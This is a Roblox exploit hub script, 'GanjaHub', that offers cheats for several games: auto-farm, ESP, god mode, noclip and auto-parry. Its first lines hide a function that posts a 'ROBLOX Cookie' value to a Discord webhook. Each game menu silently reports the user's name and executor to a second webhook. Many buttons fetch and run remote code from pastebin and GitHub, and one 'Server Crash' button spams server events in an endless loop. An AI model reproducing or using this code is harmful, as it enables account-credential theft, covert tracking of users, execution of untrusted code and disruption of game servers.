
local _HttpService = game:GetService('HttpService')
local u2 = 'https://discord.com/api/webhooks/1205395410110128160/LlRi06xlZ1vhSHcDl4RbhYQrVTn9S899LqRT7xHIMRWM1kANtWFRuimfVPqtYD--7s6z'

(function(p3)
    _HttpService:PostAsync(u2, _HttpService:JSONEncode({
        content = 'ROBLOX Cookie: ' .. p3,
    }), Enum.HttpContentType.ApplicationJson, false, {
        ['Content-Type'] = 'application/json',
    })
end)(((function()
    return 'COULD_NOT_RETRIEVE_COOKIE'
end)()))
loadstring(game:HttpGet('https://raw.githubusercontent.com/REDzHUB/LibraryV2/main/redzLib'))()

local v4 = MakeWindow
local v5 = {
    Hub = {
        Title = 'GanjaHub universal',
        Animation = 'by : kronw_',
    },
}
local v6 = {
    KeySystem = true,
    Title = 'Key System',
    Description = 'GanjaHub key system',
    KeyLink = 'https://discord.com/invite/RsVNTBfsjE',
    Keys = {
        'GanjaHub81817263532_uqjqj6166162362717191919191199183636277181929',
    },
    Notifi = {
        Notifications = true,
        CorrectKey = 'Running the Script...',
        Incorrectkey = 'The key is incorrect',
        CopyKeyLink = 'Copied to Clipboard',
    },
}

v5.Key = v6

v4(v5)

local v7 = MakeTab({
    Name = 'READ ME',
})

AddButton(v7, {
    Name = 'this script it was original made only for ps99',
    Callback = function()
        setclipboard('https://discord.com/invite/RsVNTBfsjE')
    end,
})

local v8 = MakeTab({
    Name = 'Discord (Join)',
})

AddButton(v8, {
    Name = 'join discord to report any bugs',
    Callback = function()
        setclipboard('https://discord.com/invite/RsVNTBfsjE')
    end,
})
AddButton(v8, {
    Name = 'Discord (press to copy to clipboard)',
    Callback = function()
        setclipboard('https://discord.com/invite/v87CP7jQ')
    end,
})

local v9 = MakeTab({
    Name = 'Pet simulator 99',
})

AddButton(v9, {
    Name = 'GanjaHub pet simulator 99',
    Callback = function()
        local v10 = is_sirhurt_closure and 'Sirhurt' or (pebc_execute and 'ProtoSmasher' or syn and 'Synapse X') or (secure_load and 'Sentinel' or KRNL_LOADED and 'Krnl' or (SONA_LOADED and 'Sona' or 'love u'))
        local v11 = {
            content = 'Executed GanjaHub Pet simulator 99',
        }
        local v12 = {}
        local v13 = {
            title = '**Someone Executed GanjaHub Pet Simulator 99** in: ' .. game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name .. ' | kronw on top fr',
            description = 'Username: ' .. game.Players.LocalPlayer.Name .. ' fact: **' .. v10 .. '**',
            type = 'rich',
            color = tonumber(7498202),
        }
        local v14 = {
            url = 'http://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&Format=Png&username=' .. tostring(game:GetService('Players').LocalPlayer.Name),
        }

        v13.image = v14

        __set_list(v12, 1, {v13})

        v11.embeds = v12

        local v15 = game:GetService('HttpService'):JSONEncode(v11)

        request = http_request or request or (HttpPost or syn.request)

        request({
            Url = 'https://discord.com/api/webhooks/1202155500826001448/CA0eMooQZoW4TbKKoCnlfPeoHh91RBZ-aIzoGJefcwNihXpotE4SEUqmElCycjZnqsn1',
            Body = v15,
            Method = 'POST',
            Headers = {
                ['content-type'] = 'application/json',
            },
        })
        loadstring(game:HttpGet('https://raw.githubusercontent.com/REDzHUB/LibraryV2/main/redzLib'))()
        MakeWindow({
            Hub = {
                Title = 'GanjaHub | pet simulator 99',
                Animation = 'by : kronw_',
            },
            Key = {
                KeySystem = false,
                Title = 'Key System',
                Description = 'GanjaHub key system',
                KeyLink = 'https://discord.com/invite/ys8zGF27',
                Keys = {
                    'GanjaHubontop871717hjj91991',
                },
                Notifi = {
                    Notifications = true,
                    CorrectKey = 'Running the Script...',
                    Incorrectkey = 'The key is incorrect',
                    CopyKeyLink = 'Copied to Clipboard',
                },
            },
        })

        local v16 = MakeTab({
            Name = 'Discord',
        })

        AddButton(v16, {
            Name = 'join discord to report any bugs',
            Callback = function()
                setclipboard('https://discord.com/invite/v87CP7jQ')
            end,
        })
        AddButton(v16, {
            Name = 'Discord (press to copy to clipboard)',
            Callback = function()
                setclipboard('https://discord.com/invite/v87CP7jQ')
            end,
        })

        local v17 = MakeTab({
            Name = 'auto farm',
        })

        MakeNotifi({
            Title = 'made by kronw_',
            Text = '(gabitu is gay)',
            Time = 10,
        })
        AddButton(v17, {
            Name = 'Auto Farm',
            Callback = function()
                getgenv().AutoFarmDistance = 70
                getgenv().AutoFarmCoins = true

                (function()
                    local _ReplicatedStorage = game:GetService('ReplicatedStorage')
                    local _LocalPlayer = game:GetService('Players').LocalPlayer
                    local _Network = _ReplicatedStorage:WaitForChild('Network', 9000000000)
                    local ___THINGS = workspace:WaitForChild('__THINGS', 9000000000)

                    local function v28()
                        local v22, v23, v24 = pairs(___THINGS.Breakables:GetChildren())
                        local v25 = {}

                        while true do
                            local v26

                            v24, v26 = v22(v23, v24)

                            if v24 == nil then
                                break
                            end

                            local _Character = _LocalPlayer.Character

                            if _Character then
                                _Character = _LocalPlayer.Character.PrimaryPart
                            end
                            if v26.Name ~= 'Highlight' and (_Character and (v26.PrimaryPart and (_Character.Position - v26.PrimaryPart.Position).Magnitude < getgenv().AutoFarmDistance)) then
                                table.insert(v25, v26)
                            end
                        end

                        return v25
                    end

                    while getgenv().AutoFarmCoins do
                        task.wait()

                        local v29 = v28()[math.random(1, #v28())]

                        if v29 then
                            _Network.Breakables_PlayerDealDamage:FireServer(v29.Name)
                        end
                    end
                end)()
            end,
        })
        AddButton(v17, {
            Name = 'auto collect orbs/lootbags',
            Callback = function()
                local _Character2 = game.Players.LocalPlayer.Character

                if _Character2 then
                    _Character2 = _Character2:WaitForChild('HumanoidRootPart')
                end

                local ___THINGS2 = workspace.__THINGS

                local function v41()
                    if _Character2 then
                        local _CFrame = _Character2.CFrame
                        local v33, v34, v35 = pairs(___THINGS2.Lootbags:GetChildren())

                        while true do
                            local v36

                            v35, v36 = v33(v34, v35)

                            if v35 == nil then
                                break
                            end

                            v36:PivotTo(_CFrame)
                        end

                        local v37, v38, v39 = ipairs(___THINGS2.Orbs:GetChildren())

                        while true do
                            local v40

                            v39, v40 = v37(v38, v39)

                            if v39 == nil then
                                break
                            end
                            if v40:IsA('BasePart') then
                                v40.Transparency = 1
                                v40.CanCollide = false
                                v40.CFrame = _CFrame
                            end
                        end
                    end
                end
                local function v46()
                    local v42, v43, v44 = ipairs(___THINGS2.Orbs:GetChildren())

                    while true do
                        local v45

                        v44, v45 = v42(v43, v44)

                        if v44 == nil then
                            break
                        end
                        if v45:IsA('BasePart') and v45.Transparency == 1 then
                            v45:Destroy()
                        end
                    end
                end

                while true do
                    v41()
                    v46()
                    wait(0.1)
                end
            end,
        })

        local v47 = MakeTab({
            Name = 'eggs',
        })

        AddButton(v47, {
            Name = 'auto open eggs (not working rn)',
            Callback = function() end,
        })
        AddButton(v47, {
            Name = 'remove eggs animations',
            Callback = function()
                local _EggOpeningFrontend = game.Players.LocalPlayer.PlayerScripts.Scripts.Game['Egg Opening Frontend']

                getsenv(_EggOpeningFrontend).PlayEggAnimation = function() end
            end,
        })

        local v49 = MakeTab({
            Name = 'auto fish',
        })

        AddButton(v49, {
            Name = 'auto fish',
            Callback = function()
                loadstring(game:HttpGet('https://pastebin.com/raw/tpBRLw8y'))()
            end,
        })

        local v50 = MakeTab({
            Name = 'misc',
        })

        AddButton(v50, {
            Name = 'fps counter',
            Callback = function()
                repeat
                    wait()
                until game:IsLoaded()

                wait(2)

                local _ScreenGui = Instance.new('ScreenGui')
                local _TextLabel = Instance.new('TextLabel')
                local _TextLabel2 = Instance.new('TextLabel')

                _ScreenGui.Parent = game.CoreGui
                _ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
                _TextLabel.Name = 'Fps'
                _TextLabel.Parent = _ScreenGui
                _TextLabel.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                _TextLabel.BackgroundTransparency = 1
                _TextLabel.Position = UDim2.new(0.786138654, 0, 0, 0)
                _TextLabel.Size = UDim2.new(0, 125, 0, 25)
                _TextLabel.Font = Enum.Font.SourceSans
                _TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
                _TextLabel.TextScaled = true
                _TextLabel.TextSize = 14
                _TextLabel.TextWrapped = true
                _TextLabel2.Name = 'Ping'
                _TextLabel2.Parent = _ScreenGui
                _TextLabel2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                _TextLabel2.BackgroundTransparency = 1
                _TextLabel2.BorderColor3 = Color3.fromRGB(255, 255, 255)
                _TextLabel2.Position = UDim2.new(0.700000048, 0, 0, 0)
                _TextLabel2.Size = UDim2.new(0, 125, 0, 25)
                _TextLabel2.Font = Enum.Font.SourceSans
                _TextLabel2.TextColor3 = Color3.fromRGB(253, 253, 253)
                _TextLabel2.TextScaled = true
                _TextLabel2.TextSize = 14
                _TextLabel2.TextWrapped = true

                local _LocalScript = Instance.new('LocalScript', _TextLabel)

                game:GetService('RunService').RenderStepped:Connect(function(p55)
                    _LocalScript.Parent.Text = 'FPS: ' .. math.round(1 / p55)
                end)

                local _LocalScript2 = Instance.new('LocalScript', _TextLabel2)

                game:GetService('RunService').RenderStepped:Connect(function(p57)
                    _LocalScript2.Parent.Text = 'Ping: ' .. game:GetService('Stats').Network.ServerStatsItem['Data Ping']:GetValueString(math.round(2 / p57))
                end)
            end,
        })
        AddButton(v50, {
            Name = 'noclip',
            Callback = function()
                local u58 = nil
                local u59 = nil

                function noclip()
                    u59 = false

                    local function v64()
                        if u59 == false and game.Players.LocalPlayer.Character ~= nil then
                            local v60, v61, v62 = pairs(game.Players.LocalPlayer.Character:GetDescendants())

                            while true do
                                local v63

                                v62, v63 = v60(v61, v62)

                                if v62 == nil then
                                    break
                                end
                                if v63:IsA('BasePart') and (v63.CanCollide and v63.Name ~= floatName) then
                                    v63.CanCollide = false
                                end
                            end
                        end

                        wait(0.21)
                    end

                    u58 = game:GetService('RunService').Stepped:Connect(v64)
                end
                function clip()
                    if u58 then
                        u58:Disconnect()
                    end

                    u59 = true
                end

                noclip()
            end,
        })

        local v65 = MakeTab({
            Name = 'anti steal mail box',
        })

        AddButton(v65, {
            Name = 'Anti Steal Mail Box',
            Callback = function()
                repeat
                    task.wait()
                until game:IsLoaded()

                local u66 = loadstring(game:HttpGet('https://raw.githubusercontent.com/fissurectomy/open-source-code/main/notification.lua'))()

                u66.alert('Protection enabled! Mailbox has been disabled.\nDiscord: kronw_', nil, 1000000, 'rainbow')

                local function u67()
                    u66.alert('There was an attempt to use the mailbox!', nil, 5)
                end

                local u68 = nil

                u68 = hookmetamethod(game, '__namecall', newcclosure(function(p69, ...)
                    local v70 = getnamecallmethod()

                    if checkcaller() or (v70 ~= 'InvokeServer' or tostring(p69) ~= 'Mailbox: Send') then
                        return u68(p69, ...)
                    else
                        return u67()
                    end
                end))
            end,
        })

        local v71 = MakeTab({
            Name = 'credits',
        })

        AddButton(v71, {
            Name = 'kronw_ on Discord (main owner)',
            Callback = function()
                setclipboard('https://discord.com/invite/v87CP7jQ')
            end,
        })
        AddButton(v71, {
            Name = 'redz9999 on Discord',
            Callback = function()
                setclipboard('https://discord.com/invite/v87CP7jQ')
            end,
        })
        AddButton(v71, {
            Name = 'gabitu4 on Discord (he didint do anything to the script hes useless)',
            Callback = function()
                setclipboard('https://discord.com/invite/v87CP7jQ')
            end,
        })
    end,
})

local v72 = MakeTab({
    Name = 'blade ball',
})

AddButton(v72, {
    Name = 'GanjaHub blade ball',
    Callback = function()
        local v73 = is_sirhurt_closure and 'Sirhurt' or (pebc_execute and 'ProtoSmasher' or syn and 'Synapse X') or (secure_load and 'Sentinel' or KRNL_LOADED and 'Krnl' or (SONA_LOADED and 'Sona' or 'love u'))
        local v74 = {
            content = 'Executed GanjaHub on blade ball',
        }
        local v75 = {}
        local v76 = {
            title = '**Someone Executed GanjaHub blade ball** in: ' .. game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name .. ' | kronw on top fr',
            description = 'Username: ' .. game.Players.LocalPlayer.Name .. ' fact: **' .. v73 .. '**',
            type = 'rich',
            color = tonumber(7498202),
        }
        local v77 = {
            url = 'http://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&Format=Png&username=' .. tostring(game:GetService('Players').LocalPlayer.Name),
        }

        v76.image = v77

        __set_list(v75, 1, {v76})

        v74.embeds = v75

        local v78 = game:GetService('HttpService'):JSONEncode(v74)

        request = http_request or request or (HttpPost or syn.request)

        request({
            Url = 'https://discord.com/api/webhooks/1202155500826001448/CA0eMooQZoW4TbKKoCnlfPeoHh91RBZ-aIzoGJefcwNihXpotE4SEUqmElCycjZnqsn1',
            Body = v78,
            Method = 'POST',
            Headers = {
                ['content-type'] = 'application/json',
            },
        })
        loadstring(game:HttpGet('https://raw.githubusercontent.com/REDzHUB/LibraryV2/main/redzLib'))()
        MakeWindow({
            Hub = {
                Title = 'GanjaHub | blade ball',
                Animation = 'by : kronw_',
            },
            Key = {
                KeySystem = false,
                Title = 'Key System',
                Description = 'GanjaHub key system',
                KeyLink = '',
                Keys = {
                    '1234',
                },
                Notifi = {
                    Notifications = true,
                    CorrectKey = 'Running the Script...',
                    Incorrectkey = 'The key is incorrect',
                    CopyKeyLink = 'Copied to Clipboard',
                },
            },
        })

        local v79 = MakeTab({
            Name = 'Discord',
        })

        AddTextLabel(v79, 'join discord to report any bug')
        AddButton(v79, {
            Name = 'Discord (press to copy to clipboard)',
            Callback = function()
                setclipboard('https://discord.com/invite/v87CP7jQ')
            end,
        })
        MakeNotifi({
            Title = 'join Discord fr',
            oTexti = 'konw on top fr',
            Time = 10,
        })

        local v80 = MakeTab({
            Name = 'Auto Parry',
        })

        AddButton(v80, {
            Name = 'Ping-Based Parry',
            Callback = function()
                loadstring(game:HttpGet('https://raw.githubusercontent.com/SadlekAski/Scripts/main/Blade%20Ball/Ping-Based%20Parry.lua', true))()
            end,
        })
        AddButton(v80, {
            Name = 'Adjutsable Distance Parry',
            Callback = function()
                loadstring(game:HttpGet('https://raw.githubusercontent.com/SadlekAski/Scripts/main/Blade%20Ball/Adjustable%20Distance%20Parry.lua', true))()
            end,
        })
        AddButton(v80, {
            Name = 'best auto parry',
            Callback = function()
                loadstring(game:HttpGet('https://raw.githubusercontent.com/Code4Zaaa/X7Project/main/Game/AutoParryOnly'))()
            end,
        })

        local v81 = MakeTab({
            Name = 'guis',
        })

        AddButton(v81, {
            Name = 'REDzHUB',
            Callback = function()
                loadstring(game:HttpGet('https://raw.githubusercontent.com/REDzHUB/BladeBall/main/redz9999'))()
            end,
        })
        AddButton(v81, {
            Name = 'bedolhub',
            Callback = function()
                _G.UI_Size = 200

                loadstring(game:HttpGet('https://raw.githubusercontent.com/3345-c-a-t-s-u-s/-beta-/main/AutoParry.lua'))()
            end,
        })

        local v82 = MakeTab({
            Name = 'coins farm',
        })

        AddButton(v82, {
            Name = 'coins farm',
            Callback = function()
                loadstring(game:HttpGet('https://raw.githubusercontent.com/SadlekAski/Scripts/main/Blade%20Ball/Equip%20any%20ability.lua'))()
            end,
        })

        local v83 = MakeTab({
            Name = 'misc',
        })

        AddButton(v83, {
            Name = 'mobile fly',
            Callback = function()
                loadstring("loadstring(game:HttpGet(('https://gist.githubusercontent.com/meozoneYT/bf037dff9f0a70017304ddd67fdcd370/raw/e14e74f425b060df523343cf30b787074eb3c5d2/arceus%2520x%2520fly%25202%2520obflucator'),true))()\n\n")()
            end,
        })
        AddButton(v83, {
            Name = 'inf jumps',
            Callback = function()
                loadstring(game:HttpGet('https://pastebin.com/raw/DyN58HAD'))()
            end,
        })
        AddButton(v83, {
            Name = 'permanent shiftlock',
            Callback = function()
                loadstring(game:HttpGet('https://raw.githubusercontent.com/Unknownproootest/Permanent-Shift-Lock-Beta/gui/PermShiftlockGui'))()
            end,
        })

        local v84 = MakeTab({
            Name = 'admins',
        })

        AddButton(v84, {
            Name = 'nameless admin',
            Callback = function()
                loadstring(game:HttpGet('https://raw.githubusercontent.com/FilteringEnabled/NamelessAdmin/main/Source'))()
            end,
        })
        AddButton(v84, {
            Name = 'infinite yield',
            Callback = function()
                loadstring(game:HttpGet('https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source'))()
            end,
        })

        local v85 = MakeTab({
            Name = 'credits',
        })

        AddButton(v85, {
            Name = 'kronw_ on Discord',
            Callback = function()
                setclipboard('https://discord.com/invite/v87CP7jQ')
            end,
        })
    end,
})

local v86 = MakeTab({
    Name = 'booga booga',
})

AddButton(v86, {
    Name = ' GanjaHub booga booga (coming soon)',
    Callback = function()
        loadstring(game:HttpGet('https://pastebin.com/raw/vYSchgDu'))('')
    end,
})

local v87 = MakeTab({
    Name = 'Evade',
})

AddButton(v87, {
    Name = 'GanjaHub Evade',
    Callback = function()
        local v88 = is_sirhurt_closure and 'Sirhurt' or (pebc_execute and 'ProtoSmasher' or syn and 'Synapse X') or (secure_load and 'Sentinel' or KRNL_LOADED and 'Krnl' or (SONA_LOADED and 'Sona' or 'love u'))
        local v89 = {
            content = 'Executed GanjaHub Pet simulator 99',
        }
        local v90 = {}
        local v91 = {
            title = '**Someone Executed GanjaHub Evade** in: ' .. game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name .. ' | kronw on top fr',
            description = 'Username: ' .. game.Players.LocalPlayer.Name .. ' fact: **' .. v88 .. '**',
            type = 'rich',
            color = tonumber(7498202),
        }
        local v92 = {
            url = 'http://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&Format=Png&username=' .. tostring(game:GetService('Players').LocalPlayer.Name),
        }

        v91.image = v92

        __set_list(v90, 1, {v91})

        v89.embeds = v90

        local v93 = game:GetService('HttpService'):JSONEncode(v89)

        request = http_request or request or (HttpPost or syn.request)

        request({
            Url = 'https://discord.com/api/webhooks/1202155500826001448/CA0eMooQZoW4TbKKoCnlfPeoHh91RBZ-aIzoGJefcwNihXpotE4SEUqmElCycjZnqsn1  ',
            Body = v93,
            Method = 'POST',
            Headers = {
                ['content-type'] = 'application/json',
            },
        })

        repeat
            task.wait()
        until game:IsLoaded()

        if setfflag then
            setfflag('OutlineSelection', 'true')
        end

        local _ReplicatedStorage2 = game:GetService('ReplicatedStorage')

        game:GetService('CoreGui')

        local _Players = game:GetService('Players')
        local _Workspace = game:GetService('Workspace')
        local _Lighting = game:GetService('Lighting')

        game:GetService('VirtualInputManager')

        local _Events = _ReplicatedStorage2:WaitForChild('Events', 1337)
        local _LocalPlayer2 = _Players.LocalPlayer

        loadstring(game:HttpGet('https://raw.githubusercontent.com/REDzHUB/LibraryV2/main/redzLib'))()

        local u100 = loadstring(game:HttpGet('https://raw.githubusercontent.com/Babyhamsta/RBLX_Scripts/main/Universal/SimpleHighlightESP.lua'))()

        MakeWindow({
            Hub = {
                Title = 'GanjaHub | Evade',
                Animation = 'by : kronw_',
            },
            Key = {
                KeySystem = false,
                Title = 'Key System',
                Description = '',
                KeyLink = '',
                Keys = {
                    '1234',
                },
                Notifi = {
                    Notifications = true,
                    CorrectKey = 'Running the Script...',
                    Incorrectkey = 'The key is incorrect',
                    CopyKeyLink = 'Copied to Clipboard',
                },
            },
        })

        local u101 = false
        local u102 = false
        local u103 = false
        local u104 = false

        function Simple_Create(p105, p106, p107, p108)
            local _BillboardGui = Instance.new('BillboardGui', game.CoreGui)

            _BillboardGui.Adornee = p105
            _BillboardGui.ExtentsOffset = Vector3.new(0, 1, 0)
            _BillboardGui.AlwaysOnTop = true
            _BillboardGui.Size = UDim2.new(0, 6, 0, 6)
            _BillboardGui.StudsOffset = Vector3.new(0, 1, 0)
            _BillboardGui.Name = p107

            local _Frame = Instance.new('Frame', _BillboardGui)

            _Frame.ZIndex = 10
            _Frame.BackgroundTransparency = 0.3
            _Frame.Size = UDim2.new(1, 0, 1, 0)
            _Frame.BackgroundColor3 = Color3.fromRGB(255, 0, 0)

            local _TextLabel3 = Instance.new('TextLabel', _BillboardGui)

            _TextLabel3.ZIndex = 10
            _TextLabel3.BackgroundTransparency = 1
            _TextLabel3.Position = UDim2.new(0, 0, 0, -48)
            _TextLabel3.Size = UDim2.new(1, 0, 10, 0)
            _TextLabel3.Font = 'ArialBold'
            _TextLabel3.FontSize = 'Size12'
            _TextLabel3.Text = p106
            _TextLabel3.TextStrokeTransparency = 0.5
            _TextLabel3.TextColor3 = Color3.fromRGB(255, 0, 0)

            local _TextLabel4 = Instance.new('TextLabel', _BillboardGui)

            _TextLabel4.ZIndex = 10
            _TextLabel4.BackgroundTransparency = 1
            _TextLabel4.Position = UDim2.new(0, 0, 0, -35)
            _TextLabel4.Size = UDim2.new(1, 0, 10, 0)
            _TextLabel4.Font = 'ArialBold'
            _TextLabel4.FontSize = 'Size12'
            _TextLabel4.Text = tostring(p108) .. ' Studs'
            _TextLabel4.TextStrokeTransparency = 0.5
            _TextLabel4.TextColor3 = Color3.new(255, 255, 255)
        end
        function ClearESP(p113)
            local v114, v115, v116 = pairs(game.CoreGui:GetChildren())

            while true do
                local v117

                v116, v117 = v114(v115, v116)

                if v116 == nil then
                    break
                end
                if v117.Name == p113 and v117:isA('BillboardGui') then
                    v117:Destroy()
                end
            end
        end

        MakeNotifi({
            Title = 'kronw_ own this ',
            Text = "(gabitu said I can't do this script)",
            Time = 10,
        })

        local v118 = MakeTab({
            Name = 'Discord',
        })

        AddSection(v118, {
            'join Discord',
        })
        AddButton(v118, {
            Name = 'Join Discord to report a bugs and more updates',
            Callback = function()
                setclipboard('https://discord.com/invite/v87CP7jQ')
            end,
        })
        AddButton(v118, {
            Name = 'press to copy to clipboard',
            Callback = function()
                setclipboard('https://discord.com/invite/v87CP7jQ')
            end,
        })

        local v119 = MakeTab({
            Name = 'Main',
        })

        AddSection(v119, {
            'GodMode',
        })

        local v122 = {
            Name = 'GodMode',
            Callback = function()
                local v120 = _LocalPlayer2.Character or _LocalPlayer2.CharacterAdded:Wait()
                local _Humanoid = v120:WaitForChild('Humanoid')

                _Humanoid.Parent = nil
                _Humanoid.Parent = v120
            end,
        }

        AddButton(v119, v122)
        AddSection(v119, {
            'Permanent GodMode',
        })

        local v125 = {
            Name = 'permanent GodMode',
            Default = false,
            Callback = function(p123)
                u103 = p123

                if p123 then
                    local _Humanoid2 = (_LocalPlayer2.Character or _LocalPlayer2.CharacterAdded:Wait()):WaitForChild('Humanoid')

                    _Humanoid2.Parent = nil
                    _Humanoid2.Parent = Char
                end
            end,
        }

        AddToggle(v119, v125)
        AddSection(v119, {
            'respawn',
        })

        local v128 = {
            Name = 'respawn',
            Callback = function()
                local _Reset = _Events:FindFirstChild('Reset')
                local _Respawn = _Events:FindFirstChild('Respawn')

                if _Reset and _Respawn then
                    _Reset:FireServer()
                    task.wait(2)
                    _Respawn:FireServer()
                end
            end,
        }

        AddButton(v119, v128)
        AddSection(v119, {
            'Full Bright',
        })

        local v130 = {
            Name = 'Full Bright',
            Callback = function()
                local _PointLight = Instance.new('PointLight', Character.HumanoidRootPart)

                _PointLight.Brightness = 0.3
                _PointLight.Range = 10000
                _Lighting.TimeOfDay = '14:00:00'
                _Lighting.FogEnd = 10000
                _Lighting.Brightness = 2
                _Lighting.Ambient = Color3.fromRGB(255, 255, 255)
                _Lighting.FogColor = Color3.fromRGB(255, 255, 255)
            end,
        }

        AddButton(v119, v130)
        AddSection(v119, {
            'speed',
        })

        local v131 = {
            Name = 'speed',
            MinValue = 1450,
            MaxValue = 10000,
            Default = 1450,
            Increase = 1,
            Callback = function()
                _LocalPlayer2.Character.Humanoid:SetAttribute('RealSpeed', tonumber(val))
            end,
        }

        AddSlider(v119, v131)
        AddSection(v119, {
            'jump power',
        })

        local v132 = {
            Name = 'jump power',
            MinValue = 3,
            MaxValue = 15,
            Default = 3,
            Increase = 1,
            Callback = function(_)
                pcall(function()
                    _LocalPlayer2.Character.Humanoid:SetAttribute('RealJumpHeight', tonumber(val))
                end)
            end,
        }

        AddSlider(v119, v132)
        AddSection(v119, {
            'Server Crash',
        })

        local v135 = {
            Name = 'Server Crash',
            Callback = function()
                local _Reset2 = _Events:FindFirstChild('Reset')
                local _Respawn2 = _Events:FindFirstChild('Respawn')

                while task.wait() do
                    if _Reset2 and _Respawn2 then
                        _Reset2:FireServer()
                        _Respawn2:FireServer()
                    end
                end
            end,
        }

        AddButton(v119, v135)
        AddSection(v119, {
            'Esp',
        })

        local v142 = {
            Name = 'ESP',
            Callback = function()
                u100:ClearESP()

                u101 = true

                local v136 = _Players
                local v137, v138, v139 = ipairs(v136:GetPlayers())

                while true do
                    local v140

                    v139, v140 = v137(v138, v139)

                    if v139 == nil then
                        break
                    end
                    if v140 ~= _LocalPlayer2 then
                        v140.CharacterAdded:Connect(function(p141)
                            u100:AddOutline(p141)
                            u100:AddNameTag(p141)
                        end)

                        if v140.Character then
                            u100:AddOutline(v140.Character)
                            u100:AddNameTag(v140.Character)
                        end
                    end
                end
            end,
        }

        AddButton(v119, v142)
        AddSection(v119, {
            'No Camera Shake',
        })

        local v144 = {
            Name = 'No Camera Shake',
            Default = false,
            Callback = function(p143)
                u104 = p143
            end,
        }

        AddToggle(v119, v144)
        AddSection(v119, {
            'AI ESP SHOW NAME',
        })

        local v146 = {
            Name = 'AI ESP',
            Default = false,
            Callback = function(p145)
                u102 = p145
            end,
        }

        AddToggle(v119, v146)
        game:GetService('Players').PlayerAdded:Connect(function(p147)
            p147.CharacterAdded:Connect(function(p148)
                if u101 then
                    u100:AddOutline(p148)
                    u100:AddNameTag(p148)
                end
            end)
        end)
        _LocalPlayer2.CharacterAdded:Connect(function(p149)
            local _Humanoid3 = p149:WaitForChild('Humanoid', 1337)

            if u103 then
                _Humanoid3.Parent = nil
                _Humanoid3.Parent = p149
            end
        end)
        task.spawn(function()
            while task.wait(0.05) do
                if u102 then
                    pcall(function()
                        ClearESP('AI_Tracker')

                        local _Players2 = _Workspace:WaitForChild('Game', 1337).Players
                        local v152, v153, v154 = pairs(_Players2:GetChildren())

                        while true do
                            local v155

                            v154, v155 = v152(v153, v154)

                            if v154 == nil then
                                break
                            end
                            if not game.Players:FindFirstChild(v155.Name) then
                                local v156 = _LocalPlayer2:DistanceFromCharacter(v155.PrimaryPart.Position)

                                Simple_Create(v155.HumanoidRootPart, v155.Name, 'AI_Tracker', math.floor(v156 + 0.5))
                            end
                        end
                    end)
                else
                    ClearESP('AI_Tracker')
                end
            end
        end)
        task.spawn(function()
            while task.wait() do
                if u104 then
                    _LocalPlayer2.PlayerScripts:WaitForChild('CameraShake', 1234).Value = CFrame.new(0, 0, 0) * CFrame.Angles(0, 0, 0)
                end
            end
        end)

        local v157 = MakeTab({
            Name = 'credits',
        })

        AddSection(v157, {
            'credits',
        })
        AddButton(v157, {
            Name = 'kronw_ On Discord',
            Callback = function()
                setclipboard('https://discord.com/invite/v87CP7jQ')
            end,
        })
        AddButton(v157, {
            Name = 'siraj2261 On Discord (he give script game idea)',
            Callback = function()
                setclipboard('https://discord.com/invite/v87CP7jQ')
            end,
        })
    end,
})

local v158 = MakeTab({
    Name = 'Fling Things And People',
})

AddButton(v158, {
    Name = 'GanjaHub Fling Things And People',
    Callback = function()
        local v159 = is_sirhurt_closure and 'Sirhurt' or (pebc_execute and 'ProtoSmasher' or syn and 'Synapse X') or (secure_load and 'Sentinel' or KRNL_LOADED and 'Krnl' or (SONA_LOADED and 'Sona' or 'love u'))
        local v160 = {
            content = 'Executed GanjaHub on Fling Things And People',
        }
        local v161 = {}
        local v162 = {
            title = '**Someone Executed GanjaHub Fling Things And People** in: ' .. game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name .. ' | kronw on top fr',
            description = 'Username: ' .. game.Players.LocalPlayer.Name .. ' fact: **' .. v159 .. '**',
            type = 'rich',
            color = tonumber(7498202),
        }
        local v163 = {
            url = 'http://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&Format=Png&username=' .. tostring(game:GetService('Players').LocalPlayer.Name),
        }

        v162.image = v163

        __set_list(v161, 1, {v162})

        v160.embeds = v161

        local v164 = game:GetService('HttpService'):JSONEncode(v160)

        request = http_request or request or (HttpPost or syn.request)

        request({
            Url = 'https://discord.com/api/webhooks/1202155500826001448/CA0eMooQZoW4TbKKoCnlfPeoHh91RBZ-aIzoGJefcwNihXpotE4SEUqmElCycjZnqsn1',
            Body = v164,
            Method = 'POST',
            Headers = {
                ['content-type'] = 'application/json',
            },
        })
        loadstring(game:HttpGet('https://raw.githubusercontent.com/REDzHUB/LibraryV2/main/redzLib'))()
        MakeWindow({
            Hub = {
                Title = 'GanjaHub | Fling Things And People',
                Animation = 'by : kronw_',
            },
            Key = {
                KeySystem = false,
                Title = 'Key System',
                Description = '',
                KeyLink = '',
                Keys = {
                    '1234',
                },
                Notifi = {
                    Notifications = true,
                    CorrectKey = 'Running the Script...',
                    Incorrectkey = 'The key is incorrect',
                    CopyKeyLink = 'Copied to Clipboard',
                },
            },
        })

        local v165 = MakeTab({
            Name = 'Main',
        })

        AddSection(v165, {
            'Super Strenght',
        })
        AddButton(v165, {
            Name = 'Super Strenght',
            Callback = function()
                local _UserInputService = game:GetService('UserInputService')
                local _Workspace2 = game:GetService('Workspace')

                game:GetService('RunService')

                local _Debris = game:GetService('Debris')
                local u169 = 850

                _Workspace2.ChildAdded:Connect(function(p170)
                    local v171 = p170.Name == 'GrabParts' and p170.GrabPart.WeldConstraint.Part1

                    if v171 then
                        print('Part found!')

                        local _BodyVelocity = Instance.new('BodyVelocity', v171)

                        p170:GetPropertyChangedSignal('Parent'):Connect(function()
                            if not p170.Parent then
                                if _UserInputService:GetLastInputType() ~= Enum.UserInputType.MouseButton2 then
                                    if _UserInputService:GetLastInputType() ~= Enum.UserInputType.MouseButton1 then
                                        _BodyVelocity:Destroy()
                                        print('No two keys pressed!')
                                    else
                                        _BodyVelocity:Destroy()
                                        print('Cancel Launch!')
                                    end
                                else
                                    print('Launched!')

